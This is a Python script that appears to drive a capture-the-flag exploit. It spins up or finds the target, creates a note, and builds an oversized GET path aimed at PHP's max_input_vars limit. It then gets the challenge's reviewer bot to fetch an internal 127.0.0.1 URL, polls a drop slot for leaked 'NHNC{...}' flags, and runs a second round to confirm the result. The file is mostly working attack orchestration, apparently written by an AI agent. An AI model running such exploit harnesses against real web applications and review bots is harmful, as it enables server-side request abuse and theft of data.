#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import json
import os
import re
import time
from pathlib import Path


ROOT = Path(__file__).resolve().parent
OUT_JSON = ROOT / "112_fire_and_verify_get_max_input_vars.json"
OUT_TXT = ROOT / "112_fire_and_verify_get_max_input_vars.out"
FLAG_RE = re.compile(r"NHNC\{[^}\r\n]{1,200}\}")


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


remote28 = load("remote28_for_112", "28_remote_reviewer_payload_probe.py")
e110 = load("exploit110_for_112", "110_remote_get_max_input_vars_exploit.py")
e111 = load("exploit111_for_112", "111_remote_get_max_input_vars_exploit_threaded.py")


def urls_from_env_or_inbox() -> tuple[str, str, str]:
    web = os.environ.get("WEB_URL", "").strip()
    review = os.environ.get("REVIEW_URL", "").strip()
    if web and review:
        return web.rstrip("/") + "/", review.rstrip("/") + "/", "env"
    inbox = (ROOT.parent / "INBOX.md").read_text(encoding="utf-8", errors="replace")
    web_m = re.search(r"(?:Web|web)[^\n]*(https?://[^\s)]+)", inbox)
    review_m = re.search(r"(?:Review|review)[^\n]*(https?://[^\s)]+)", inbox)
    if web_m and review_m:
        return web_m.group(1).rstrip("/") + "/", review_m.group(1).rstrip("/") + "/", "inbox"
    return "", "", ""


def exploit_once(web_url: str, review_url: str, label: str) -> dict:
    marker = f"COD112_{label}_{int(time.time())}"
    slot = f"codex112_{label}_{int(time.time())}"
    row: dict = {"label": label, "marker": marker, "slot": slot}
    loc = e110.remote17.create_note(web_url, e110.raw_name(), b"", "codex112-" + label)
    row["note_location"] = loc
    if not loc:
        row["error"] = "draft failed"
        return row
    path = e110.build_overflow_path(loc, slot, marker, 1100)
    internal = "http://127.0.0.1:8080" + path
    row["path_len"] = len(path)
    row["internal_url_len"] = len(internal)
    row["direct_check"] = e110.direct_check(web_url, path)
    row["before"] = remote28.read_drop(web_url, slot)
    row["review"] = remote28.submit_review(review_url, internal)
    row["observations"] = e110.poll_drop(web_url, slot, 60)
    values = "\n".join(o["value"] for o in row["observations"])
    row["flags"] = FLAG_RE.findall(values)
    row["marker_seen"] = marker in values
    row["success"] = bool(row["flags"]) and row["marker_seen"]
    row["value_joined_prefix"] = values[:1000]
    return row


def main() -> int:
    report: dict = {"approach": "fire GET max_input_vars exploit and verify with second marker round-trip"}
    started = False
    start_report = {}
    rc = 0
    try:
        web_url, review_url, source = urls_from_env_or_inbox()
        if not web_url or not review_url:
            start_report, web_url, review_url = e111.start_instance_threaded()
            started = bool(web_url and review_url)
            source = "instancer-threaded"
            report["start"] = start_report
        report["url_source"] = source
        report["web_url"] = web_url
        report["review_url"] = review_url
        if not web_url or not review_url:
            rc = 1
            return rc
        first = exploit_once(web_url, review_url, "first")
        report["first"] = first
        if first.get("success"):
            second = exploit_once(web_url, review_url, "verify")
            report["verify"] = second
            first_flag = first["flags"][0]
            report["verified_flag"] = first_flag if second.get("marker_seen") and first_flag in second.get("flags", []) else ""
        else:
            report["verified_flag"] = ""
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
        rc = 1
    finally:
        if started:
            try:
                report["delete"] = e111.delete_instance(start_report)
            except Exception as exc:
                report["delete_exception"] = {"type": type(exc).__name__, "message": str(exc)}
        OUT_JSON.write_text(json.dumps(report, indent=2, sort_keys=True), encoding="utf-8")
        lines = [
            "# fire and verify GET max_input_vars exploit",
            f"url_source={report.get('url_source')} web_url={report.get('web_url')} review_url={report.get('review_url')}",
            f"first_success={report.get('first', {}).get('success')} first_marker={report.get('first', {}).get('marker_seen')} first_flags={report.get('first', {}).get('flags')}",
            f"verify_success={report.get('verify', {}).get('success')} verify_marker={report.get('verify', {}).get('marker_seen')} verify_flags={report.get('verify', {}).get('flags')}",
            f"verified_flag={report.get('verified_flag')!r}",
            f"exception={report.get('exception')} delete={report.get('delete')}",
        ]
        for key in ("first", "verify"):
            row = report.get(key) or {}
            if row:
                lines.append(f"{key}: direct={json.dumps(row.get('direct_check'), sort_keys=True)} review_status={row.get('review', {}).get('status')} value={row.get('value_joined_prefix')!r}")
        OUT_TXT.write_text("\n".join(lines) + "\n", encoding="utf-8")
        print(OUT_TXT.read_text())
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
